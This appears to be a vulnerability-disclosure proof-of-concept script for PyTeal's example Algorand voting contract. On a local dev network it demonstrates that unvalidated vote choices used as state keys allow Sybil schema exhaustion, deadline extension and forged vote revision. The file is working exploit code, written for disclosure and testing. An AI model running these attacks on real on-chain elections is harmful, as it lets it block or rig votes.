#!/usr/bin/env python3
"""
F1 - examples/application/vote.py: unvalidated global-key write.

The vote choice (Txn.application_args[1]) is used verbatim as a global-state key
in App.globalPut(choice, choice_tally + Int(1)). There is no candidate whitelist
and no reserved-key protection. Demonstrated on separate instances:

  Scenario 0  : a clean election completes and declares a winner.
  Scenario A  : 20 Sybil accounts (one vote each) write 20 arbitrary uint keys,
                filling the 24-uint global schema. Every later vote for a NEW
                candidate is rejected by the ledger:
                "store integer count 25 exceeds schema integer count 24".
                Votes for EXISTING keys still succeed; CloseOut does not free a
                slot (it writes 0, it does not delete the key).
  Scenario B1 : a vote for "VoteEnd" extends the deadline. An identical late vote
                is rejected on a control instance and accepted on the tampered one.
  Scenario B2 : a vote for "RegEnd" forges registration/voting overlap, enabling an
                atomic closeout -> re-opt-in -> re-vote cycle during voting.

Environment: localnet dev-mode (1 txn / 1 atomic group = 1 round).
The example module is imported verbatim from PYTEAL_REPO.
"""
import base64, importlib.util, json, os, time
from pathlib import Path

from algosdk import account, mnemonic, transaction, kmd
from algosdk.v2client import algod
from pyteal import compileTeal, Mode

ALGOD_URL   = os.environ.get("ALGOD_URL", "http://localhost:4001")
ALGOD_TOKEN = os.environ.get("ALGOD_TOKEN", "a" * 64)
KMD_URL     = os.environ.get("KMD_URL", "http://localhost:4002")
KMD_TOKEN   = os.environ.get("KMD_TOKEN", "a" * 64)
PYTEAL_REPO = Path(os.environ.get("PYTEAL_REPO", ".")).resolve()
TEAL_VERSION = 6
RESERVED = {"Creator", "RegBegin", "RegEnd", "VoteBegin", "VoteEnd"}
N_SYBIL, N_HONEST = 20, 3
ART = Path(__file__).parent

client = algod.AlgodClient(ALGOD_TOKEN, ALGOD_URL)

def _load(name, rel):
    spec = importlib.util.spec_from_file_location(name, PYTEAL_REPO / rel)
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m); return m

vote = _load("vote_example", "examples/application/vote.py")
APPROVAL = base64.b64decode(client.compile(
    compileTeal(vote.approval_program(), mode=Mode.Application, version=TEAL_VERSION))["result"])
CLEAR = base64.b64decode(client.compile(
    compileTeal(vote.clear_state_program(), mode=Mode.Application, version=TEAL_VERSION))["result"])
G_SCHEMA = transaction.StateSchema(24, 1)
L_SCHEMA = transaction.StateSchema(0, 1)

def funder():
    mn = os.environ.get("FUNDED_MNEMONIC")
    if mn:
        sk = mnemonic.to_private_key(mn); return account.address_from_private_key(sk), sk
    k = kmd.KMDClient(KMD_TOKEN, KMD_URL)
    wid = next(w["id"] for w in k.list_wallets() if w["name"] == "unencrypted-default-wallet")
    wh = k.init_wallet_handle(wid, ""); addr = k.list_keys(wh)[0]
    return addr, k.export_key(wh, "", addr)

def sp():
    p = client.suggested_params(); p.fee = 1000; p.flat_fee = True; return p

def send(txn, sk):
    txid = client.send_transaction(txn.sign(sk))
    return transaction.wait_for_confirmation(client, txid, 10)

def send_group(txns, sks):
    gid = (getattr(transaction, "calculate_group_id", None) or transaction.calculate_gid)(txns)
    signed = []
    for t, sk in zip(txns, sks):
        t.group = gid; signed.append(t.sign(sk))
    txid = client.send_transactions(signed)
    return transaction.wait_for_confirmation(client, txid, 10)

def pay(sender, sk, receiver, amt):
    return send(transaction.PaymentTxn(sender, sp(), receiver, amt, note=b"poc"), sk)

def ensure_round(target, sender, sk):
    while client.status()["last-round"] < target:
        pay(sender, sk, sender, 0)

def state(app_id):
    out = {}
    for kv in client.application_info(app_id)["params"].get("global-state", []):
        k = base64.b64decode(kv["key"]).decode(); v = kv["value"]
        out[k] = v["uint"] if v["type"] == 2 else base64.b64decode(v["bytes"])
    return out

def uint_count(app_id):
    return sum(1 for kv in client.application_info(app_id)["params"]["global-state"]
               if kv["value"]["type"] == 2)

def create(creator, sk, windows):
    args = [x.to_bytes(8, "big") for x in windows]
    txn = transaction.ApplicationCreateTxn(creator, sp(), transaction.OnComplete.NoOpOC,
                                           APPROVAL, CLEAR, G_SCHEMA, L_SCHEMA, args)
    return send(txn, sk)["application-index"]

def optin(addr, sk, app_id):
    return send(transaction.ApplicationOptInTxn(addr, sp(), app_id), sk)

def vote_txn(addr, app_id, choice):
    return transaction.ApplicationNoOpTxn(addr, sp(), app_id, app_args=[b"vote", choice])

def vote(addr, sk, app_id, choice):
    return send(vote_txn(addr, app_id, choice), sk)

def expect_reject(txn, sk, substrs, timeout=15.0):
    """Submit a transaction expected to fail; return the ledger/pool error.
    Polls pending_transaction_info: a rejected txn produces no new block in
    dev-mode, so confirmation-waiting alone could stall."""
    try:
        txid = client.send_transaction(txn.sign(sk))
    except Exception as e:
        msg = str(e)
        if any(s in msg for s in substrs):
            return msg
        raise AssertionError(f"unexpected submit error: {msg}")
    end = time.time() + timeout
    while time.time() < end:
        try:
            info = client.pending_transaction_info(txid)
        except Exception:
            info = {}
        err = info.get("pool-error") or ""
        if err:
            if not any(s in err for s in substrs):
                raise AssertionError(f"unexpected rejection: {err}")
            return err
        if info.get("confirmed-round", 0) > 0:
            raise AssertionError("expected rejection, but transaction confirmed")
        time.sleep(0.2)
    raise AssertionError("no rejection observed before timeout")

def dump(name, obj):
    (ART / name).write_text(json.dumps(obj, indent=2, default=str))

def new_acct():
    sk, addr = account.generate_account(); return addr, sk

CREATOR, CREATOR_SK = funder()

print("=" * 72); print("SCENARIO 0 - NORMAL FLOW: a clean election works")
print("=" * 72)
r0 = client.status()["last-round"]
app0 = create(CREATOR, CREATOR_SK, [r0 + 1, r0 + 7, r0 + 8, r0 + 100])
honest = [new_acct() for _ in range(3)]
for a, sk in honest: pay(CREATOR, CREATOR_SK, a, 1_000_000)
for a, sk in honest: optin(a, sk, app0)
ensure_round(r0 + 8, CREATOR, CREATOR_SK)
vote(honest[0][0], honest[0][1], app0, b"choiceA")
vote(honest[1][0], honest[1][1], app0, b"choiceA")
vote(honest[2][0], honest[2][1], app0, b"choiceB")
s = state(app0)
winner = max((v, k) for k, v in s.items() if k not in RESERVED and isinstance(v, int))
print(f"tallies: choiceA={s['choiceA']} choiceB={s['choiceB']}  winner={winner[1]}")
assert s["choiceA"] == 2 and s["choiceB"] == 1 and winner[1] == "choiceA"
dump("0_normal.json", s)
print("PASS: normal election completes and a winner is declared.\n")

print("=" * 72); print("SCENARIO A - ELECTION DoS via Sybil schema exhaustion")
print("=" * 72)
r0 = client.status()["last-round"]
n = N_SYBIL + N_HONEST
reg_end, vote_begin = r0 + 1 + 2 * n, r0 + 2 + 2 * n
appA = create(CREATOR, CREATOR_SK, [r0 + 1, reg_end, vote_begin, r0 + 400])
sybils  = [new_acct() for _ in range(N_SYBIL)]
victims = [new_acct() for _ in range(N_HONEST)]
for a, sk in sybils + victims: pay(CREATOR, CREATOR_SK, a, 1_000_000)
for a, sk in sybils + victims: optin(a, sk, appA)
ensure_round(vote_begin, CREATOR, CREATOR_SK)

before = {"uint_used": uint_count(appA), "global_state": state(appA)}
dump("A_before.json", before)
print(f"BEFORE attack: uint slots {before['uint_used']}/24 (4 setup keys).")

vote(sybils[0][0], sybils[0][1], appA, b"seed_00")
expect_reject(vote_txn(sybils[0][0], appA, b"seed_00b"), sybils[0][1], ("rejected",))
print("one-vote-per-account enforced (2nd vote by same account rejected).")

for i in range(1, N_SYBIL):
    vote(sybils[i][0], sybils[i][1], appA, f"seed_{i:02d}".encode())
mid = uint_count(appA)
print(f"AFTER 20 Sybil votes: uint slots {mid}/24 -> SCHEMA FULL")
assert mid == 24

errA = expect_reject(vote_txn(victims[0][0], appA, b"choiceA"), victims[0][1],
                     ("exceeds schema integer count",))
print(f"honest vote 'choiceA' REJECTED: {errA}")

vote(victims[1][0], victims[1][1], appA, b"seed_00")
print("control: vote for EXISTING key 'seed_00' still succeeds.")

send(transaction.ApplicationCloseOutTxn(sybils[0][0], sp(), appA), sybils[0][1])
errA2 = expect_reject(vote_txn(victims[2][0], appA, b"choiceA"), victims[2][1],
                      ("exceeds schema integer count",))
after = {"uint_used": uint_count(appA), "global_state": state(appA),
         "honest_vote_error": errA, "post_closeout_error": errA2}
dump("A_after.json", after)
print("AFTER closeout: 'choiceA' STILL rejected -> election bricked for the window.")
print("PASS: Scenario A end-to-end (normal flow -> exhaustion -> persistent DoS).\n")

print("=" * 72); print("SCENARIO B1 - RESERVED-KEY TAMPER: extend the voting deadline")
print("=" * 72)
def b1_instance(tamper):
    r0 = client.status()["last-round"]
    app = create(CREATOR, CREATOR_SK, [r0 + 1, r0 + 5, r0 + 6, r0 + 8])
    atk, atk_sk = new_acct(); late, late_sk = new_acct()
    pay(CREATOR, CREATOR_SK, atk, 1_000_000); pay(CREATOR, CREATOR_SK, late, 1_000_000)
    optin(atk, atk_sk, app); optin(late, late_sk, app)
    orig_ve = state(app)["VoteEnd"]
    if tamper:
        ensure_round(r0 + 5, CREATOR, CREATOR_SK)
        vote(atk, atk_sk, app, b"VoteEnd")
    ensure_round(r0 + 8, CREATOR, CREATOR_SK)
    return app, (late, late_sk), orig_ve, r0 + 9

appC1, lateC, veC, lateR_C = b1_instance(tamper=False)
errC = expect_reject(vote_txn(lateC[0], appC1, b"choiceA"), lateC[1],
                     ("assert", "rejected", "logic eval error"))
print(f"CONTROL : late vote at round {lateR_C} > original VoteEnd {veC} -> REJECTED")

appE1, lateE, veE, lateR_E = b1_instance(tamper=True)
veE_after = state(appE1)["VoteEnd"]
vote(lateE[0], lateE[1], appE1, b"choiceA")
sE = state(appE1)
print(f"EXPLOIT : VoteEnd {veE} -> {veE_after}; late vote at round {lateR_E} ACCEPTED "
      f"(choiceA={sE.get('choiceA')})")
assert veE_after == veE + 1 and sE.get("choiceA") == 1
dump("B1.json", {"control_error": errC, "orig_VoteEnd": veE, "tampered_VoteEnd": veE_after,
                 "late_vote_round": lateR_E, "late_vote_tally": sE.get("choiceA")})
print("PASS: deadline is attacker-controlled; a late vote flips reject->accept.\n")

print("=" * 72); print("SCENARIO B2 - FORGED OVERLAP: atomic vote revision")
print("=" * 72)
r0 = client.status()["last-round"]
R = r0 + 6
appC = create(CREATOR, CREATOR_SK, [r0 + 1, R - 1, R, r0 + 100])
A, A_sk = new_acct(); V, V_sk = new_acct()
pay(CREATOR, CREATOR_SK, A, 1_000_000); pay(CREATOR, CREATOR_SK, V, 1_000_000)
optin(A, A_sk, appC); optin(V, V_sk, appC)

ensure_round(R - 1, CREATOR, CREATOR_SK)
assert client.status()["last-round"] == R - 1

b2_before = state(appC)
print(f"BEFORE: RegEnd={b2_before['RegEnd']} VoteBegin={b2_before['VoteBegin']} "
      f"(no overlap: RegEnd < VoteBegin)")
assert b2_before["RegEnd"] < b2_before["VoteBegin"]

params = sp()
def noop(addr, args): return transaction.ApplicationNoOpTxn(addr, params, appC, app_args=args)
def closeout(addr):   return transaction.ApplicationCloseOutTxn(addr, params, appC)
def optin_t(addr):    return transaction.ApplicationOptInTxn(addr, params, appC)

txns = [
    noop(V, [b"vote", b"choiceA"]),
    noop(A, [b"vote", b"RegEnd"]),
    closeout(V),
    optin_t(V),
    noop(V, [b"vote", b"choiceB"]),
]
sks = [V_sk, A_sk, V_sk, V_sk, V_sk]
send_group(txns, sks)

b2_after = state(appC)
dump("B2_before.json", b2_before); dump("B2_after.json", b2_after)
print(f"AFTER : RegEnd={b2_after['RegEnd']} choiceA={b2_after.get('choiceA',0)} "
      f"choiceB={b2_after.get('choiceB',0)}")
assert b2_after["RegEnd"] == R == b2_after["VoteBegin"]
assert b2_after.get("choiceA", 0) == 0 and b2_after.get("choiceB", 0) == 1
print("PASS: reserved-key tamper forged overlap; a vote was revised during voting.")

print("\nALL F1 SCENARIOS PASSED.")
print("Artifacts:", ", ".join(sorted(p.name for p in ART.glob("*.json"))))
